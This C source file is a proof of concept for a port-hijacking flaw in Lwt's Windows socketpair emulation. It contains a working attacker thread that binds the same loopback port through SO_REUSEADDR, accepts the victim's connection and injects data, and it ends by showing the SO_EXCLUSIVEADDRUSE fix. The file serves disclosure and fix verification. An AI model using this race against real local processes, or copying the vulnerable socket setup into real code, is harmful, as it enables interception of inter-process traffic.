/*
 * Demonstrates issue #10: SO_REUSEADDR on Windows allows port hijacking
 * in Lwt's socketpair emulation (lwt_unix_socketpair in lwt_unix_stubs.c).
 *
 * The attack: Lwt's socketpair emulation works by:
 *   1. Creating a listener socket on 127.0.0.1, port 0 (random ephemeral port)
 *   2. Setting SO_REUSEADDR on the listener
 *   3. Binding, listening
 *   4. Getting the assigned port via getsockname
 *   5. Connecting a second socket to that port
 *   6. Accepting the connection
 *
 * On Windows, SO_REUSEADDR allows ANOTHER process to bind to the same
 * address:port. An attacker can:
 *   - Continuously bind to loopback ports with SO_REUSEADDR
 *   - When Lwt's socketpair creates a listener, the attacker can bind to the
 *     same port and race to accept the connection before the legitimate listener
 *
 * This program demonstrates the attack with two components:
 *   - The "victim" mimics Lwt's socketpair
 *   - The "attacker" races to hijack the connection
 *
 * COMPILE: cl /W4 socketpair_hijack.c ws2_32.lib /link /out:socketpair_hijack.exe
 * (or MinGW: gcc -Wall -o socketpair_hijack.exe socketpair_hijack.c -lws2_32)
 *
 * Run two instances: one with --victim, one with --attacker
 * Or run with no args to see the self-contained demo.
 */

#ifdef _WIN32

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>

#pragma comment(lib, "ws2_32.lib")

/*
 * This reproduces Lwt's socketpair logic (from lwt_unix_stubs.c).
 * The key vulnerability is SO_REUSEADDR allowing port hijacking on Windows.
 */
static int victim_socketpair(SOCKET sockets[2], unsigned short *bound_port_out) {
    struct sockaddr_in addr;
    SOCKET listener;
    int addrlen;
    int reuse = 1;

    sockets[0] = INVALID_SOCKET;
    sockets[1] = INVALID_SOCKET;

    listener = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listener == INVALID_SOCKET) return -1;

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;  /* Let OS pick an ephemeral port */

    /* THE VULNERABILITY: SO_REUSEADDR on Windows allows another process
     * to bind to the same port. Unlike Unix, Windows SO_REUSEADDR means
     * "allow binding to an already-bound address". */
    if (setsockopt(listener, SOL_SOCKET, SO_REUSEADDR,
                   (char *)&reuse, sizeof(reuse)) == SOCKET_ERROR) {
        closesocket(listener);
        return -1;
    }

    if (bind(listener, (struct sockaddr *)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(listener);
        return -1;
    }

    addrlen = sizeof(addr);
    if (getsockname(listener, (struct sockaddr *)&addr, &addrlen) == SOCKET_ERROR) {
        closesocket(listener);
        return -1;
    }

    *bound_port_out = ntohs(addr.sin_port);
    printf("[victim] Bound to 127.0.0.1:%u\n", *bound_port_out);

    if (listen(listener, 1) == SOCKET_ERROR) {
        closesocket(listener);
        return -1;
    }

    /* Connect from client side */
    sockets[0] = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sockets[0] == INVALID_SOCKET) {
        closesocket(listener);
        return -1;
    }

    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sockets[0], (struct sockaddr *)&addr, sizeof(addr)) == SOCKET_ERROR) {
        printf("[victim] connect failed: %d\n", WSAGetLastError());
        closesocket(listener);
        closesocket(sockets[0]);
        return -1;
    }

    /* Accept on the listener */
    sockets[1] = accept(listener, NULL, NULL);
    if (sockets[1] == INVALID_SOCKET) {
        closesocket(listener);
        closesocket(sockets[0]);
        return -1;
    }

    closesocket(listener);
    return 0;
}

/*
 * Attacker: continuously tries to hijack socketpair connections by binding
 * to the same port with SO_REUSEADDR and accepting connections.
 *
 * In a real attack, the attacker would scan for ephemeral ports or monitor
 * network activity. Here we pass the port for demonstration purposes.
 */
static DWORD WINAPI attacker_thread(LPVOID arg) {
    unsigned short target_port = (unsigned short)(uintptr_t)arg;
    struct sockaddr_in addr;
    SOCKET hijack_listener;
    int reuse = 1;

    hijack_listener = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (hijack_listener == INVALID_SOCKET) {
        printf("[attacker] socket() failed: %d\n", WSAGetLastError());
        return 1;
    }

    /* Attacker also sets SO_REUSEADDR to bind to the same port */
    if (setsockopt(hijack_listener, SOL_SOCKET, SO_REUSEADDR,
                   (char *)&reuse, sizeof(reuse)) == SOCKET_ERROR) {
        printf("[attacker] setsockopt failed: %d\n", WSAGetLastError());
        closesocket(hijack_listener);
        return 1;
    }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = htons(target_port);

    /* This is the key: on Windows with SO_REUSEADDR, this bind CAN succeed
     * even though another socket is already listening on this port! */
    if (bind(hijack_listener, (struct sockaddr *)&addr, sizeof(addr)) == SOCKET_ERROR) {
        printf("[attacker] bind to port %u failed: %d\n",
               target_port, WSAGetLastError());
        printf("[attacker] (Without SO_REUSEADDR on victim, this is expected)\n");
        closesocket(hijack_listener);
        return 1;
    }

    printf("[attacker] Successfully bound to 127.0.0.1:%u (port hijacked!)\n",
           target_port);

    if (listen(hijack_listener, 5) == SOCKET_ERROR) {
        printf("[attacker] listen failed: %d\n", WSAGetLastError());
        closesocket(hijack_listener);
        return 1;
    }

    printf("[attacker] Listening... waiting for victim's connect()\n");

    /* Try to accept the victim's connection */
    SOCKET hijacked = accept(hijack_listener, NULL, NULL);
    if (hijacked != INVALID_SOCKET) {
        printf("[attacker] *** HIJACKED A CONNECTION! ***\n");
        printf("[attacker] Attacker can now read/write data meant for the socketpair!\n");

        /* Demonstrate by sending data that the victim will receive */
        const char *evil = "HIJACKED BY ATTACKER";
        send(hijacked, evil, (int)strlen(evil), 0);
        closesocket(hijacked);
    } else {
        printf("[attacker] accept failed: %d (victim connected to legitimate listener first)\n",
               WSAGetLastError());
    }

    closesocket(hijack_listener);
    return 0;
}

/*
 * Self-contained demonstration:
 * Shows that SO_REUSEADDR allows a second bind to the same port on Windows.
 * The race is inherent in the socketpair design.
 */
static void demonstrate_reuseaddr_danger(void) {
    SOCKET s1, s2;
    struct sockaddr_in addr;
    int reuse = 1;
    int addrlen;

    printf("=== Demonstrating SO_REUSEADDR port hijacking on Windows ===\n\n");

    /* Step 1: First socket binds to a random port (like Lwt's socketpair) */
    s1 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    setsockopt(s1, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;

    bind(s1, (struct sockaddr *)&addr, sizeof(addr));
    addrlen = sizeof(addr);
    getsockname(s1, (struct sockaddr *)&addr, &addrlen);

    unsigned short port = ntohs(addr.sin_port);
    printf("[demo] First socket bound to 127.0.0.1:%u with SO_REUSEADDR\n", port);
    listen(s1, 1);

    /* Step 2: Second socket tries to bind to the SAME port */
    s2 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    setsockopt(s2, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));

    addr.sin_port = htons(port);
    int ret = bind(s2, (struct sockaddr *)&addr, sizeof(addr));
    if (ret == 0) {
        printf("[demo] *** Second socket SUCCESSFULLY bound to same port! ***\n");
        printf("[demo] This means another process can hijack connections!\n");
        printf("[demo] An attacker calling listen()+accept() on this socket\n");
        printf("[demo] may intercept the socketpair's connect().\n");
    } else {
        printf("[demo] Second bind failed (error %d). \n", WSAGetLastError());
        printf("[demo] Port hijacking not possible in this configuration.\n");
    }

    printf("\n--- For comparison, without SO_REUSEADDR: ---\n");
    closesocket(s1);
    closesocket(s2);

    /* Repeat without SO_REUSEADDR */
    s1 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    /* No SO_REUSEADDR this time */

    addr.sin_port = 0;
    bind(s1, (struct sockaddr *)&addr, sizeof(addr));
    addrlen = sizeof(addr);
    getsockname(s1, (struct sockaddr *)&addr, &addrlen);
    port = ntohs(addr.sin_port);
    printf("[demo] First socket bound to 127.0.0.1:%u WITHOUT SO_REUSEADDR\n", port);
    listen(s1, 1);

    s2 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    setsockopt(s2, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));
    addr.sin_port = htons(port);
    ret = bind(s2, (struct sockaddr *)&addr, sizeof(addr));
    if (ret == 0) {
        printf("[demo] Second bind succeeded (attacker can still hijack if they use SO_REUSEADDR).\n");
    } else {
        printf("[demo] Second bind failed (error %d).\n", WSAGetLastError());
    }

    printf("\n--- With SO_EXCLUSIVEADDRUSE (the fix): ---\n");
    closesocket(s1);
    closesocket(s2);

    s1 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    int exclusive = 1;
    setsockopt(s1, SOL_SOCKET, SO_EXCLUSIVEADDRUSE, (char *)&exclusive, sizeof(exclusive));

    addr.sin_port = 0;
    bind(s1, (struct sockaddr *)&addr, sizeof(addr));
    addrlen = sizeof(addr);
    getsockname(s1, (struct sockaddr *)&addr, &addrlen);
    port = ntohs(addr.sin_port);
    printf("[demo] First socket bound to 127.0.0.1:%u with SO_EXCLUSIVEADDRUSE\n", port);
    listen(s1, 1);

    s2 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    setsockopt(s2, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));
    addr.sin_port = htons(port);
    ret = bind(s2, (struct sockaddr *)&addr, sizeof(addr));
    if (ret == 0) {
        printf("[demo] Second bind succeeded (unexpected!).\n");
    } else {
        printf("[demo] Second bind REJECTED (error %d). Port hijacking prevented!\n",
               WSAGetLastError());
    }

    closesocket(s1);
    closesocket(s2);
}

/*
 * Full race demonstration: starts the victim's socketpair process and
 * an attacker thread that tries to hijack mid-creation.
 */
static void demonstrate_race(void) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    printf("\n=== Full race demonstration ===\n\n");

    /* First, get the port the victim will use by doing a preliminary bind */
    SOCKET probe = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    struct sockaddr_in addr;
    int addrlen = sizeof(addr);
    int reuse = 1;
    setsockopt(probe, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    bind(probe, (struct sockaddr *)&addr, sizeof(addr));
    getsockname(probe, (struct sockaddr *)&addr, &addrlen);
    unsigned short port = ntohs(addr.sin_port);
    closesocket(probe);

    printf("[race] Victim will likely get port %u (or nearby)\n", port);
    printf("[race] In practice, attacker would scan ephemeral port range.\n");
    printf("[race] Starting attacker on port, then victim...\n\n");

    /* In a real scenario, we'd need to predict the port. For demonstration,
     * we use the actual victim and let the attacker target its port. */
    SOCKET pair[2];
    unsigned short actual_port;

    /* Start attacker before victim completes */
    /* First do victim's bind+listen to get the port */
    SOCKET listener = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, (char *)&reuse, sizeof(reuse));
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    bind(listener, (struct sockaddr *)&addr, sizeof(addr));
    addrlen = sizeof(addr);
    getsockname(listener, (struct sockaddr *)&addr, &addrlen);
    actual_port = ntohs(addr.sin_port);
    printf("[race] Victim listener on port %u\n", actual_port);
    listen(listener, 1);

    /* Now launch attacker targeting this port BEFORE victim connects */
    HANDLE attacker = CreateThread(NULL, 0, attacker_thread,
                                   (LPVOID)(uintptr_t)actual_port, 0, NULL);

    /* Give attacker time to bind and listen */
    Sleep(100);

    /* Victim's connect — may go to attacker's listener! */
    SOCKET client = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = htons(actual_port);
    int cret = connect(client, (struct sockaddr *)&addr, sizeof(addr));
    if (cret == 0) {
        printf("[race] Victim connected to port %u — but to WHICH listener?\n",
               actual_port);

        /* Try to receive on the client to see if attacker sent data */
        char buf[256] = {0};
        /* Set a short timeout so we don't hang */
        int timeout = 1000;
        setsockopt(client, SOL_SOCKET, SO_RCVTIMEO, (char *)&timeout, sizeof(timeout));
        int n = recv(client, buf, sizeof(buf) - 1, 0);
        if (n > 0) {
            buf[n] = '\0';
            printf("[race] *** RECEIVED FROM ATTACKER: \"%s\" ***\n", buf);
            printf("[race] The socketpair has been hijacked!\n");
        } else {
            printf("[race] No attacker data received (connected to legitimate listener)\n");
        }
    }

    WaitForSingleObject(attacker, 3000);
    CloseHandle(attacker);
    closesocket(client);
    closesocket(listener);
}

int main(int argc, char *argv[]) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    demonstrate_reuseaddr_danger();
    demonstrate_race();

    WSACleanup();
    return 0;
}

#else
#include <stdio.h>
int main(void) {
    printf("This test is Windows-only.\n");
    printf("On Unix, SO_REUSEADDR has different (safer) semantics.\n");
    return 0;
}
#endif
